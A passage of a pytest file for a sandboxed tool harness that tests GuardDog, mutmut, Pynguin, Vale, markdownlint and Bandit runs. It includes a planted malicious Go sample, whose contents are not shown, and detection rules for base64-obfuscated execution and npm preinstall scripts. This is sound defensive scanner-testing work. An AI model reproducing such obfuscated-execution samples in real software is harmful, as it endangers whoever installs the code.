        "pkg/mod/github.com/a/b@v1.0.0/go.mod": "module github.com/a/b\n",
        "pkg/mod/github.com/a/b@v1.0.0/sub/go.mod": "module github.com/a/b/sub\n",
        "pkg/mod/golang.org/x/text@v0.14.0/go.mod": "module golang.org/x/text\n"})
    found, _locks = mod.targets(cache)
    assert [t["uri"] for t in found] == ["pkg/mod/github.com/a/b@v1.0.0",
                                         "pkg/mod/golang.org/x/text@v0.14.0"]
    # Its go.mod is verified too (each module it requires, from Go's module proxy).
    assert [d["uri"] for d in mod.dependency_files(ws)] == ["go.mod", "tools/go.mod"]


# Jailed: the working copy's Go module and one from the person's Library are scanned with
# its Go rules, offline, the threat located in its file.
@pytest.mark.skipif(not _ready("guarddog"), reason="GuardDog is not installed here, or no sandbox")
def test_guarddog_flags_a_go_module_folder_in_its_jail(tmp_path):
    ws = _sample(tmp_path / "ws", {"go.mod": "module example.com/berries\n\ngo 1.22\n",
                                   "main.go": GO_PLAIN, "internal/evil/evil.go": GO_EVIL})
    lib = _sample(tmp_path / "lib" / "helper", {"go.mod": "module example.com/helper\n",
                                                "helper.go": GO_EVIL.replace("evil", "helper")})
    before = _tree(ws)
    outcome, out, _gate = scan("guarddog", ws, tmp_path, inputs={"library": lib.parent},
                               ro=(lib.parent,))
    assert outcome.status == "completed", outcome
    report = json.loads((out / "guarddog.json").read_text(encoding="utf-8"))
    gos = [p for p in report["packages"] if p["ecosystem"] == "go"]
    assert sorted(p["path"] for p in gos) == sorted([str(ws), str(lib)]), gos
    assert all(not (p["result"].get("errors") or {}) for p in gos), gos
    errors = {(r["ruleId"], r["locations"][0]["physicalLocation"]["artifactLocation"]["uri"])
              for r in _results(out) if r["level"] == "error"}
    assert ("threat-runtime-obfuscation-base64exec", "internal/evil/evil.go") in errors, errors
    assert ("threat-runtime-obfuscation-base64exec", "helper/helper.go") in errors, errors
    assert not any(uri.endswith("main.go") for _r, uri in errors)
    assert _tree(ws) == before


# ------------------------------------------------------------------ mutmut and Pynguin
# They run the project's own code, so every program it starts is checked at the kernel by the
# run's safety check (here one that records and allows), through Haskap's real run path.

class _Checker:
    # The run's safety check: records every program it is asked about and allows it; its run
    # folder holds the exec record.
    def __init__(self, run_dir: Path) -> None:
        self.run_dir = run_dir
        self.asked: list[str] = []

    async def check(self, action, **kw):
        from harness.runtime import risk_checker

        self.asked.append(action.command)
        return risk_checker.Decision(True, "fine")


def _run_entry(entry_id: str, point: str, ws: Path, run_dir: Path, inputs=None,
               proxy_port: int = 0, model: str = ""):
    import shutil
    import tempfile

    from harness.entries import broker
    from harness.entries import run as entry_run
    from harness.runtime import proxy

    checker = _Checker(run_dir)
    ptmp = Path(tempfile.mkdtemp(prefix="hxq-", dir="/tmp"))
    b = broker.Broker(ptmp / broker.SOCKET_NAME, private_tmp=ptmp, writable=[run_dir]).start()
    try:
        outcome = entry_run.run_entry(
            entry_id, point, proxy_state=proxy.ProxyState({}, generations={}),
            proxy_port=proxy_port, provider=model.split("/", 1)[0] if model else "",
            workspace=ws, outputs_dir=run_dir / "out", scratch=run_dir / "scratch",
            inputs=inputs or {}, connection="api_key", model=model, checker=checker,
            broker_path=str(ptmp / broker.SOCKET_NAME), tmp=ptmp)
    finally:
        b.stop()
        shutil.rmtree(ptmp, ignore_errors=True)
    return outcome, run_dir / "out", checker


# A program the sample's tests start, checked before it runs: /bin/true, on Windows Python
# itself (the jail's interpreter, which a test finds as sys.executable).
TOOL = "[sys.executable, '-c', 'pass']" if sys.platform == "win32" else "['/bin/true']"
PROJECT = {
    "src/calc.py": ("def add(a, b):\n    return a + b\n\n\n"
                    "def is_adult(age):\n    return age >= 18\n"),
    # Its tests check add well but is_adult only far from the boundary: a mutant of >= to >
    # survives.
    "tests/test_calc.py": ("import subprocess\nimport sys\n\nfrom calc import add, is_adult\n\n\n"
                           "def test_add():\n    assert add(2, 3) == 5\n"
                           "    assert add(-1, 1) == 0\n\n\n"
                           "def test_is_adult():\n    assert is_adult(40)\n"
                           "    assert not is_adult(3)\n\n\n"
                           # A program its tests start, checked before it runs.
                           "def test_a_tool_runs():\n"
                           f"    assert subprocess.run({TOOL}).returncode == 0\n"),
    "pyproject.toml": ("[tool.mutmut]\nsource_paths = [\"src/\"]\n"
                       "pytest_add_cli_args_test_selection = [\"tests/\"]\n\n"
                       "[tool.pytest.ini_options]\npythonpath = [\"src\"]\n"),
}


@pytest.mark.skipif(not _ready("mutmut"), reason="mutmut is not installed here, or no sandbox")
def test_mutmut_scores_the_tests_and_shows_the_mutant_they_miss(tmp_path):
    ws = _sample(tmp_path / "ws", PROJECT)
    before = _tree(ws)
    outcome, out, _checker = _run_entry("mutmut", "score", ws, tmp_path)
    assert outcome.status == "completed", outcome
    data = json.loads((out / "mutation.json").read_text(encoding="utf-8"))
    assert 0 < data["score_percent"] < 100, data
    assert data["stats"]["survived"] >= 1
    report = (out / "mutation-report.md").read_text(encoding="utf-8")
    assert "Score:" in report and "is_adult" in report and "> 18" in report, report
    assert _tree(ws) == before
    # The program its tests started was checked before it ran (the safety check's own rules
    # cleared it), and recorded with Haskap's launch.
    from harness.runtime import execve_guard

    rows = execve_guard.read_record(tmp_path / execve_guard.RECORD_NAME)
    tool = (lambda a: a[1:2] == ["-c"] and a[0].lower().endswith("python.exe")) \
        if sys.platform == "win32" else (lambda a: a[:1] == ["/bin/true"])
    assert any(tool(r["argv"]) and r["via"] != "launch"
               and r["decision"] == "allow" for r in rows), rows
    assert {r["via"] for r in rows} >= {"launch"}, rows



# Its badge; its results kept in its home, so a second run of a chosen mutant goes on from them;
# and its apply entry point writing a surviving mutant into the working copy.
@pytest.mark.skipif(not _ready("mutmut"), reason="mutmut is not installed here, or no sandbox")
def test_mutmut_keeps_its_results_and_applies_a_mutant(tmp_path, monkeypatch):
    import shutil

    from adapters.mutmut_adapter import runner as mutmut_runner
    from harness.entries import homes

    monkeypatch.setattr(homes, "home", lambda entry_id: tmp_path / "home" / entry_id)
    ws = _sample(tmp_path / "ws", PROJECT)

    def fresh():
        for d in ("out", "scratch"):
            shutil.rmtree(tmp_path / d, ignore_errors=True)

    outcome, out, _c = _run_entry("mutmut", "score", ws, tmp_path)
    assert outcome.status == "completed", outcome
    badge = json.loads((out / "mutation-badge.json").read_text(encoding="utf-8"))
    assert badge["label"] == "mutation" and badge["message"].endswith("%")
    data = json.loads((out / "mutation.json").read_text(encoding="utf-8"))
    survivor = next(n for n, s in sorted(data["mutants"].items())
                    if s == "survived" and "is_adult" in n)
    assert "The tests that run this code" in (out / "mutation-report.md").read_text(encoding="utf-8")
    ctx = type("C", (), {"workspace": ws, "entry": type("E", (), {"id": "mutmut"})()})()
    kept = mutmut_runner.cache_dir(ctx) / "mutants"
    assert kept.is_dir()
    # A second run of the chosen mutant, with one worker, from its kept results.
    task = tmp_path / "again.md"
    task.write_text(f"mutants: {survivor}\nworkers: 1\n", encoding="utf-8")
    fresh()
    again, out2, _c = _run_entry("mutmut", "score", ws, tmp_path, inputs={"task": task})
    assert again.status == "completed", again
    assert json.loads((out2 / "mutation.json").read_text(encoding="utf-8"))["mutants"][survivor] == "survived"
    # Applied to the working copy: the boundary moved, as its diff showed.
    apply = tmp_path / "apply.md"
    apply.write_text(f"mutant: {survivor}\n", encoding="utf-8")
    fresh()
    done, _out3, _c = _run_entry("mutmut", "apply", ws, tmp_path, inputs={"task": apply})
    assert done.status == "completed", done
    assert "age > 18" in (ws / "src" / "calc.py").read_text(encoding="utf-8")
    assert not (ws / "mutants").exists()


# Pynguin's Fandango layer is Windows' too: its lock holds what Windows pins otherwise (pyreadline3
# for gnureadline), and the three packages published only as source are built in the install's
# jail there, the build tools' own Windows wheels in the build lock.
def test_pynguins_fandango_layer_is_windows_too():
    from harness.entries import py_source_build

    e = registry.get("pynguin")
    layer = e.manifest.install.environments["fandango"]
    assert set(layer.platforms) == {"linux-x64", "linux-arm64", "windows-x64"}
    lock = (e.adapter_dir / layer.lockfile).read_text(encoding="utf-8")
    assert re.search(r"^pyreadline3==\S+ ; sys_platform == 'win32'", lock, re.MULTILINE)
    assert re.search(r"^gnureadline==\S+ ; sys_platform != 'win32'", lock, re.MULTILINE)
    assert [a.filename.split("-")[0] for a in py_source_build.read_builds(
        e.adapter_dir / layer.builds)] == ["py010parser", "accumulation_tree", "pyudorandom"]


@pytest.mark.skipif(not _ready("pynguin"), reason="Pynguin is not installed here, or no sandbox")
# Every module the task names is kept (none dropped), however many; without a "module:" line
# the project's own modules are used, capped at MAX_MODULES so a large repo stays bounded.
def test_pynguin_keeps_every_module_the_task_names(tmp_path):
    from types import SimpleNamespace

    from adapters.pynguin_adapter import runner

    names = [f"pkg.m{i}" for i in range(runner.MAX_MODULES + 5)]
    task = tmp_path / "task.md"
    task.write_text("\n".join(f"module: {n}" for n in names) + "\nGenerate tests.\n")
    assert runner.modules(SimpleNamespace(inputs={"task": task}), tmp_path) == names
    proj = tmp_path / "proj" / "src"
    proj.mkdir(parents=True)
    for i in range(runner.MAX_MODULES + 3):
        (proj / f"mod{i}.py").write_text("x = 1\n")
    found = runner.modules(SimpleNamespace(inputs={}), tmp_path / "proj")
    assert len(found) == runner.MAX_MODULES


@pytest.mark.skipif(not _ready("pynguin"), reason="Pynguin is not installed here, or no sandbox")
def test_pynguin_writes_tests_that_pass_into_the_working_copy(tmp_path):
    ws = _sample(tmp_path / "ws", {"src/calc.py": PROJECT["src/calc.py"]})
    task = tmp_path / "task.md"
    task.write_text("module: calc\nseconds: 10\n", encoding="utf-8")
    outcome, out, _checker = _run_entry("pynguin", "generate", ws, tmp_path,
                                        inputs={"task": task})
    assert outcome.status == "completed", outcome
    data = json.loads((out / "pynguin.json").read_text(encoding="utf-8"))
    assert [m["module"] for m in data["modules"]] == ["calc"], data
    assert data["modules"][0]["coverage"] > 0.5, data
    written = ws / "tests" / "pynguin" / "test_calc.py"
    text = written.read_text(encoding="utf-8")
    assert "import calc" in text and "def test_" in text, text
    # Only its tests were added; the code is unchanged.
    assert (ws / "src" / "calc.py").read_text(encoding="utf-8") == PROJECT["src/calc.py"]
    assert sorted(p.relative_to(ws).as_posix() for p in ws.rglob("*") if p.is_file()) == [
        "src/calc.py", "tests/pynguin/test_calc.py"]
    # The tests it wrote pass against the code (run here, with the pinned pytest).
    import subprocess

    from harness.entries import install as entry_install

    python = entry_install.installed(_entry("pynguin")) / "venv" / "bin" / "python"
    proc = subprocess.run([str(python), "-m", "pytest", "-q", "-p", "no:cacheprovider",
                           str(written)], cwd=ws, capture_output=True, text=True, timeout=120,
                          env={"PATH": "/usr/bin:/bin", "PYTHONPATH": str(ws / "src"),
                               "PYTHONDONTWRITEBYTECODE": "1"}, check=False)
    assert proc.returncode == 0, proc.stdout[-2000:] + proc.stderr[-1000:]



# A scripted Chat Completions model standing in for the run's (as Haskap's proxy answers
# the jail): every request is kept, each answered with a test of the code's one hard branch.
class _ChatModel:
    def __init__(self) -> None:
        import threading
        from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

        self.seen: list[dict] = []
        seen = self.seen
        test = ("```python\nimport calc\n\n\ndef test_secret_stays_shut():\n"
                "    assert calc.secret(5) == 'shut'\n```\n")

        class Handler(BaseHTTPRequestHandler):
            def do_POST(self):
                body = json.loads(self.rfile.read(int(self.headers.get("Content-Length") or 0)))
                seen.append({"path": self.path, "body": body,
                             "auth": self.headers.get("Authorization", "")})
                out = json.dumps({
                    "id": "c1", "object": "chat.completion", "created": 1,
                    "model": body.get("model"), "choices": [{
                        "index": 0, "finish_reason": "stop",
                        "message": {"role": "assistant", "content": test}}],
                    "usage": {"prompt_tokens": 20, "completion_tokens": 10,
                              "total_tokens": 30}}).encode()
                self.send_response(200)
                self.send_header("Content-Type", "application/json")
                self.send_header("Content-Length", str(len(out)))
                self.end_headers()
                self.wfile.write(out)

            def log_message(self, *_a):
                pass

        self.server = ThreadingHTTPServer(("127.0.0.1", 0), Handler)
        self.port = self.server.server_address[1]
        threading.Thread(target=self.server.serve_forever, daemon=True).start()

    def close(self) -> None:
        self.server.shutdown()


# The real broker and jail, Pynguin's own model-assisted search: its OpenAI client reaches the
# run's model only through the jail's one way out (the proxy's place, here the scripted model),
# with the grant token as its key and the run's model by name; the model's test is taken into
# the tests it writes, which pass.
@pytest.mark.skipif(not _ready("pynguin"), reason="Pynguin is not installed here, or no sandbox")
def test_pynguin_asks_the_runs_model_through_the_proxy_alone(tmp_path):
    # A branch its search alone is unlikely to reach (one number, by arithmetic, so not among
    # the constants it seeds its search with), left uncovered: the model is asked for it.
    code = PROJECT["src/calc.py"] + ("\n\ndef secret(code):\n"
                                     "    if code * 7919 % 1000003 == 424242:\n"
                                     "        return 'open'\n    return 'shut'\n")
    ws = _sample(tmp_path / "ws", {"src/calc.py": code})
    task = tmp_path / "task.md"
    task.write_text("module: calc\nseconds: 20\n", encoding="utf-8")
    model = _ChatModel()
    try:
        outcome, out, _checker = _run_entry("pynguin", "generate-with-model", ws, tmp_path,
                                            inputs={"task": task}, proxy_port=model.port,
                                            model="openai/gpt-5.4")
    finally:
        model.close()
    assert outcome.status == "completed", outcome
    data = json.loads((out / "pynguin.json").read_text(encoding="utf-8"))
    assert data["model"] == "gpt-5.4" and [m["module"] for m in data["modules"]] == ["calc"]
    assert model.seen, "Pynguin asked no model"
    assert all(s["path"].endswith("/chat/completions") for s in model.seen)
    assert all(s["body"]["model"] == "gpt-5.4" for s in model.seen)
    assert all(s["auth"].startswith("Bearer hx") for s in model.seen), model.seen[0]["auth"]
    # At most its first request and its bounded stall requests, for one module.
    assert len(model.seen) <= 1 + 3
    assert "calc.py" in json.dumps(model.seen[0]["body"]) or "is_adult" in json.dumps(
        model.seen[0]["body"])
    written = ws / "tests" / "pynguin" / "test_calc.py"
    assert "def test_" in written.read_text(encoding="utf-8")


@pytest.mark.skipif(not _ready("vale"), reason="Vale is not installed here, or no sandbox")
def test_vale_uses_the_styles_the_task_picks(tmp_path):
    from harness.entries.contract import RunContext

    e = _entry("vale")
    task = tmp_path / "task.md"
    task.write_text("styles: write-good, proselint\n", encoding="utf-8")
    ws = _sample(tmp_path / "ws", {"README.md": "# Notes\n\nIt was very unique.\n"})
    ctx = RunContext(entry=e, entry_point=e.manifest.entry_points[0],
                     install_dir=install.installed(e), workspace=ws,
                     outputs_dir=tmp_path / "out", scratch=tmp_path / "scratch",
                     inputs={"task": task}, connection="api_key", model="", proxy_port=0,
                     proxy_token="")
    (tmp_path / "scratch").mkdir()
    from harness.entries import run as entry_run

    entry_run.load_runner(e).prepare(ctx)
    ini = (tmp_path / "scratch" / "haskap-vale.ini").read_text(encoding="utf-8")
    assert "BasedOnStyles = Vale, write-good, proselint" in ini
    for name in ("write-good", "proselint", "Google", "Readability", "alex", "Microsoft"):
        assert (install.installed(e) / "styles" / name / "LICENSE").is_file(), name
    task.write_text("styles: Nothing\n", encoding="utf-8")
    with pytest.raises(ValueError, match="no Vale style Nothing"):
        entry_run.load_runner(e).prepare(ctx)


# A project's own style package, as `vale sync` installs one: a zip holding its style folder,
# its rule a substitution with one fix.
def _vale_package_project(root: Path) -> Path:
    import zipfile

    ws = _sample(root, {
        ".vale.ini": "StylesPath = styles\nPackages = Mine.zip\n\n[*.md]\nBasedOnStyles = Mine\n",
        "docs/a.md": "# Colours\n\nThe colour is red.\n",
        "styles/config/vocabularies/Base/accept.txt": "Colours\n"})
    with zipfile.ZipFile(ws / "Mine.zip", "w") as z:
        z.writestr("Mine/Swap.yml", "extends: substitution\nmessage: \"Use '%s' instead of "
                   "'%s'.\"\nlevel: error\nignorecase: true\naction:\n  name: replace\n"
                   "swap:\n  colour: color\n")
    return ws


# Its sync: the packages the project's .vale.ini names installed by `vale sync` into its
# StylesPath in the run's copy of the project (here a package file of its own, so nothing is
# fetched), then its lint there; the working copy is left as it is.
@pytest.mark.skipif(not _ready("vale"), reason="Vale is not installed here, or no sandbox")
def test_vale_syncs_the_projects_packages_before_it_lints(tmp_path):
    ws = _vale_package_project(tmp_path / "ws")
    before = _tree(ws)
    outcome, out, _gate = scan("vale", ws, tmp_path)
    assert outcome.status == "completed", outcome
    found = {(r["ruleId"], _where(r)) for r in _results(out)}
    assert found == {("Mine.Swap", ("a.md", 3))}, found
    assert (tmp_path / "scratch" / "project" / "styles" / "Mine" / "Swap.yml").is_file()
    assert _tree(ws) == before


# Its fix entry point: `vale fix --apply`, by the project's configuration with its packages
# synced in a copy, the fixed prose written back to the working copy and nothing else (the
# synced styles stay in the copy).
@pytest.mark.skipif(not _ready("vale"), reason="Vale is not installed here, or no sandbox")
def test_vale_fixes_the_working_copy(tmp_path):
    ws = _vale_package_project(tmp_path / "ws")
    outcome, out, _gate = scan("vale", ws, tmp_path, point_id="fix")
    assert outcome.status == "completed", outcome
    assert (ws / "docs/a.md").read_text(encoding="utf-8") == "# Colours\n\nThe color is red.\n"
    assert not (ws / "styles" / "Mine").exists()
    [row] = json.loads((out / "vale-fix.json").read_text(encoding="utf-8"))
    assert row["Applied"] == 1, row
    # With no configuration of its own: the styles the task picks, on its prose files.
    plain = _sample(tmp_path / "second" / "plain", {"README.md": "# Setup\n\nWe will utilize the tool.\n",
                                         ".venv/x.md": "We will utilize it.\n"})
    task = tmp_path / "task.md"
    task.write_text("styles: Microsoft\n", encoding="utf-8")
    outcome, out, _gate = scan("vale", plain, tmp_path / "second", point_id="fix",
                               inputs={"task": task})
    assert outcome.status == "completed", outcome
    assert (plain / "README.md").read_text(encoding="utf-8") == "# Setup\n\nWe will use the tool.\n"
    assert (plain / ".venv/x.md").read_text(encoding="utf-8") == "We will utilize it.\n"


# Its metrics entry point: `vale ls-metrics` on the working copy, its JSON kept.
@pytest.mark.skipif(not _ready("vale"), reason="Vale is not installed here, or no sandbox")
def test_vale_lists_the_metrics_of_the_working_copy(tmp_path):
    ws = _sample(tmp_path / "ws", {"a.md": "# Title\n\nOne sentence here. And two.\n",
                                   "b.txt": "Plain words.\n"})
    outcome, out, _gate = scan("vale", ws, tmp_path, point_id="metrics")
    assert outcome.status == "completed", outcome
    data = json.loads((out / "vale-metrics.json").read_text(encoding="utf-8"))
    assert {Path(k).name for k in data} == {"a.md", "b.txt"}, data
    assert data[next(k for k in data if k.endswith("a.md"))]["sentences"] == 2, data


# A package named from its library (Google, the library's index on GitHub), fetched by its
# sync through its manifest's hosts.
@pytest.mark.skipif("raw.githubusercontent.com" not in os.environ.get("HASKAP_NETWORK_ALLOW", "")
                    or "github.com" not in os.environ.get("HASKAP_NETWORK_ALLOW", ""),
                    reason="reaches GitHub (HASKAP_NETWORK_ALLOW)")
@pytest.mark.skipif(not _ready("vale"), reason="Vale is not installed here, or no sandbox")
def test_vale_syncs_a_library_package_through_its_hosts(tmp_path, monkeypatch):
    from harness.entries import way_out

    monkeypatch.setattr("harness.paths.local_only", lambda: False)
    ws = _sample(tmp_path / "ws", {
        ".vale.ini": "StylesPath = styles\nPackages = Google\n\n[*.md]\nBasedOnStyles = Google\n",
        "README.md": "# Setup\n\nWe will click the button!\n"})
    hosts = _entry("vale").manifest.network.hosts
    outcome, out, gate = scan("vale", ws, tmp_path,
                              make_gate=lambda ptmp: way_out.HostsGate(hosts, parent=ptmp))
    assert outcome.status == "completed", outcome
    assert (tmp_path / "scratch" / "project" / "styles" / "Google" / "We.yml").is_file()
    assert any(r["ruleId"].startswith("Google.") for r in _results(out))
    assert "raw.githubusercontent.com:443" in gate.reached() and gate.refused() == [], (
        gate.reached(), gate.refused())



@pytest.mark.skipif(os.environ.get("HASKAP_LIVE_PROVIDER_TESTS") != "1",
                    reason="reaches the real PyPI (HASKAP_LIVE_PROVIDER_TESTS=1)")
@pytest.mark.skipif(not _ready("guarddog"), reason="GuardDog is not installed here, or no sandbox")
def test_guarddog_verifies_a_requirements_file_through_exactly_its_hosts(tmp_path):
    from harness.entries import way_out

    ws = _sample(tmp_path / "ws", {"requirements.txt": "six==1.17.0\n"})
    hosts = _entry("guarddog").manifest.network.hosts
    # Its hosts, and its WHOIS look-ups as its manifest has them (network.whois).
    outcome, out, gate = scan("guarddog", ws, tmp_path,
                              make_gate=lambda ptmp: way_out.HostsGate(hosts, parent=ptmp,
                                                                       whois=True))
    assert outcome.status == "completed", outcome
    report = json.loads((out / "guarddog.json").read_text(encoding="utf-8"))
    [deps] = [f["dependencies"] for f in report["dependency_files"]]
    assert [(d["name"], d["version"]) for d in deps] == [("six", "1.17.0")], deps
    assert "pypi.org:443" in gate.reached() and gate.refused() == [], (gate.reached(),
                                                                       gate.refused())


# Its npm verify with --include-dev-dependencies reads a package.json's devDependencies too,
# each looked up on npm's registry through the way out (registry.npmjs.org only: the suite's
# allowed host; its other hosts are refused and recorded).
@pytest.mark.skipif("registry.npmjs.org" not in os.environ.get("HASKAP_NETWORK_ALLOW", ""),
                    reason="reaches registry.npmjs.org (HASKAP_NETWORK_ALLOW)")
@pytest.mark.skipif(not _ready("guarddog"), reason="GuardDog is not installed here, or no sandbox")
def test_guarddog_verifies_npm_dev_dependencies_when_asked(tmp_path, monkeypatch):
    from harness.entries import way_out

    monkeypatch.setattr("harness.paths.local_only", lambda: False)
    ws = _sample(tmp_path / "ws", {"package.json": json.dumps(
        {"name": "x", "version": "1.0.0", "dependencies": {"is-number": "7.0.0"},
         "devDependencies": {"is-odd": "3.0.1"}})})
    task = tmp_path / "task.md"
    task.write_text("guarddog: --include-dev-dependencies -r threat-npm-preinstall-script\n", encoding="utf-8")
    outcome, out, gate = scan("guarddog", ws, tmp_path, inputs={"task": task},
                              make_gate=lambda ptmp: way_out.HostsGate(
                                  ("registry.npmjs.org",), parent=ptmp))
    assert outcome.status == "completed", outcome
    report = json.loads((out / "guarddog.json").read_text(encoding="utf-8"))
    [deps] = [f["dependencies"] for f in report["dependency_files"]]
    assert sorted((d["name"], d["version"]) for d in deps) == [
        ("is-number", "7.0.0"), ("is-odd", "3.0.1")], deps
    assert "registry.npmjs.org:443" in gate.reached(), gate.reached()


# In a person's own run the project's own settings are read: Bandit's nosec comments,
# markdownlint's rule configuration, Vale's .vale.ini.
@pytest.mark.skipif(not all(_ready(e) for e in ("bandit", "markdownlint-cli2")),
                    reason="Bandit or markdownlint-cli2 is not installed here, or no sandbox")
def test_a_persons_run_reads_the_projects_own_settings(tmp_path):
    ws = tmp_path / "ws"
    ws.mkdir()
    (ws / "app.py").write_text("import subprocess\nsubprocess.call('ls', shell=True)  # nosec\n", encoding="utf-8")
    outcome, out, _gate = scan("bandit", ws, tmp_path)
    assert outcome.status == "completed", outcome
    # Its nosec'd shell call is not reported; the import on line 1 still is.
    assert {r.get("ruleId") for r in _results(out)} == {"B404"}
    md = tmp_path / "md"
    md.mkdir()
    (md / "README.md").write_text("# Title\n\nA line that is long enough to pass the eighty character "
                                  "limit of the default rules, by quite a lot of words.\n", encoding="utf-8")
    (md / ".markdownlint.json").write_text('{"MD013": false}\n', encoding="utf-8")
    outcome, out, _gate = scan("markdownlint-cli2", md, tmp_path)
    assert outcome.status == "completed", outcome
    assert not any(r.get("ruleId", "").startswith("MD013") for r in _results(out))


# Returns: Whether ``host`` may be reached by the suite (HASKAP_NETWORK_ALLOW) and answers.
def _online(host: str) -> bool:
    import socket

    if host not in os.environ.get("HASKAP_NETWORK_ALLOW", "").split(","):
        return False
    try:
        socket.create_connection((host, 443), timeout=5).close()
        return True
    except OSError:
        return False


# Its custom rules and plugins: which are npm packages, which of them the project has not
# installed itself, and at what version (its lockfile's, else its package.json's range).
def test_markdownlint_installs_only_the_packages_the_project_lacks(tmp_path):
    from adapters.markdownlint_cli2_adapter import runner as mod

    ws = _sample(tmp_path / "ws", {
        "package.json": json.dumps({"devDependencies": {
            "markdownlint-rule-a": "^1.2.0", "markdown-it-b": "git+https://x/y.git"}}),
        "package-lock.json": json.dumps({"packages": {
            "node_modules/@s/rule-c": {"version": "2.0.1"}}}),
        "node_modules/markdownlint-rule-here/package.json": "{}"})
    ids = mod.module_ids({"customRules": ["markdownlint-rule-a", "./rules/local.js",
                                          "@s/rule-c/sub.js", "markdownlint-rule-here",
                                          "markdownlint-rule-d"],
                          "markdownItPlugins": [["markdown-it-b", {"x": 1}], ["/abs/p.js"]]})
    assert mod.npm_specs(ws, ids) == ["markdownlint-rule-a@^1.2.0", "@s/rule-c@2.0.1",
                                      "markdownlint-rule-d", "markdown-it-b"]
    assert [mod.package_of(i) for i in ("file:///x.js", "~/r.js", "Bad_Name")] == ["", "", ""]


# A project's own custom rule (a file of the project, which requires a package the project
# installed) is loaded as markdownlint-cli2 loads it, offline: nothing to install.
@pytest.mark.skipif(not _ready("markdownlint-cli2"),
                    reason="markdownlint-cli2 is not installed here, or no sandbox")
def test_markdownlint_loads_the_projects_own_custom_rule(tmp_path):
    rule = ("const words = require('banned-words');\n"
            "module.exports = {names: ['no-banned'], description: 'No banned words',\n"
            "  tags: ['words'], parser: 'none', function: (params, onError) => {\n"
            "    params.lines.forEach((line, i) => { if (words.some((w) => line.includes(w)))"
            " onError({lineNumber: i + 1}); });\n  }};\n")
    files = {
        "README.md": "# Title\n\nThis is frobnicated.\n",
        "rules/no-banned.js": rule,
        "node_modules/banned-words/package.json": '{"name": "banned-words", "main": "i.js"}',
        "node_modules/banned-words/i.js": "module.exports = ['frobnicated'];\n",
        ".markdownlint-cli2.jsonc": '{"customRules": ["./rules/no-banned.js"]}\n'}
    ws = _sample(tmp_path / "ws", files)
    outcome, out, _gate = scan("markdownlint-cli2", ws, tmp_path)
    assert outcome.status == "completed", outcome
    assert ("no-banned", ("README.md", 3)) in {(r["ruleId"], _where(r)) for r in _results(out)}
    # Acting as a check, the project's rules are not loaded.
    ws = _sample(tmp_path / "check" / "ws", files)
    outcome, out, _gate = scan("markdownlint-cli2", ws, tmp_path / "check", as_check=True)
    assert outcome.status == "completed", outcome
    assert not any(r["ruleId"] == "no-banned" for r in _results(out))


# A custom rule named as an npm package the project has not installed: installed from npm's
# registry by the pinned npm through its way out, then used.
@pytest.mark.skipif(not _online("registry.npmjs.org"),
                    reason="reaches registry.npmjs.org (HASKAP_NETWORK_ALLOW)")
@pytest.mark.skipif(not _ready("markdownlint-cli2"),
                    reason="markdownlint-cli2 is not installed here, or no sandbox")
def test_markdownlint_installs_a_custom_rule_from_npm(tmp_path, monkeypatch):
    from harness.entries import way_out

    monkeypatch.setattr("harness.paths.local_only", lambda: False)
    ws = _sample(tmp_path / "ws", {
        "README.md": "# Title\n\nThis says foo.\n",
        "package.json": json.dumps(
            {"devDependencies": {"markdownlint-rule-search-replace": "1.2.0"}}),
        ".markdownlint-cli2.jsonc": json.dumps({
            "customRules": ["markdownlint-rule-search-replace"],
            "config": {"search-replace": {"rules": [
                {"name": "no-foo", "message": "No foo", "search": "foo", "replace": "bar"}]}}})})
    hosts = _entry("markdownlint-cli2").manifest.network.hosts
    outcome, out, gate = scan("markdownlint-cli2", ws, tmp_path,
                              make_gate=lambda ptmp: way_out.HostsGate(hosts, parent=ptmp))
    assert outcome.status == "completed", outcome
    found = [(r["ruleId"], _where(r)) for r in _results(out)]
    assert any("search-replace" in rid and where == ("README.md", 3) for rid, where in found), found
    assert (tmp_path / "scratch" / "npm" / "node_modules" / "markdownlint-rule-search-replace"
            / "package.json").is_file()
    assert "registry.npmjs.org:443" in gate.reached() and gate.refused() == []
    assert not (ws / "node_modules").exists()


@pytest.mark.skipif(not _ready("markdownlint-cli2"),
                    reason="markdownlint-cli2 is not installed here, or no sandbox")
def test_markdownlint_fixes_the_working_copy(tmp_path):
    ws = tmp_path / "ws"
    ws.mkdir()
    (ws / "README.md").write_text("# Title\n\n\n\nText   \n", encoding="utf-8")
    outcome, _out, _gate = scan("markdownlint-cli2", ws, tmp_path, point_id="fix")
    assert outcome.status == "completed", outcome
    assert (ws / "README.md").read_text(encoding="utf-8") == "# Title\n\nText\n"


# What a Mac (or Windows) installation cannot read is said: the files Vale would check whose
# reader is not in the installation are counted, with why, beside the run's result.
def test_vale_says_which_files_it_could_not_read_for_want_of_a_reader(tmp_path):
    from types import SimpleNamespace

    from adapters.vale_adapter import runner as mod

    ws, lib, inst = tmp_path / "ws", tmp_path / "lib", tmp_path / "inst"
    for f in ("a.md", "b.typ", "sub/c.typ", "node_modules/x.typ", "d.rst"):
        (ws / f).parent.mkdir(parents=True, exist_ok=True)
        (ws / f).write_text("x", encoding="utf-8")
    (lib / "e.typ").parent.mkdir(parents=True)
    (lib / "e.typ").write_text("x", encoding="utf-8")
    # A Mac's installation: Docutils there, no typst2vast.
    (inst / "venv/bin").mkdir(parents=True)
    (inst / "venv/bin/python").write_text("", encoding="utf-8")
    read = mod.readers(inst)
    assert "typst2vast" not in read and "rst2html" in read
    words = mod.unread_words(ws, read, lib)
    assert len(words) == 1 and words[0].startswith("3 Typst files (.typ) were not checked")
    assert "on Linux" in words[0]
    ctx = SimpleNamespace(workspace=ws, install_dir=inst, inputs={"library": lib})
    out = mod.with_unread(ctx, "Vale found 2 prose alerts.")
    assert out.startswith("Vale found 2 prose alerts. Note: 3 Typst files")
    # With typst2vast installed (Linux), or none to read: the detail is unchanged.
    (inst / "typst2vast").mkdir()
    (inst / "typst2vast/typst2vast").write_text("", encoding="utf-8")
    assert mod.with_unread(ctx, "done.") == "done."
    assert mod.unread_words(tmp_path / "none", read) == []
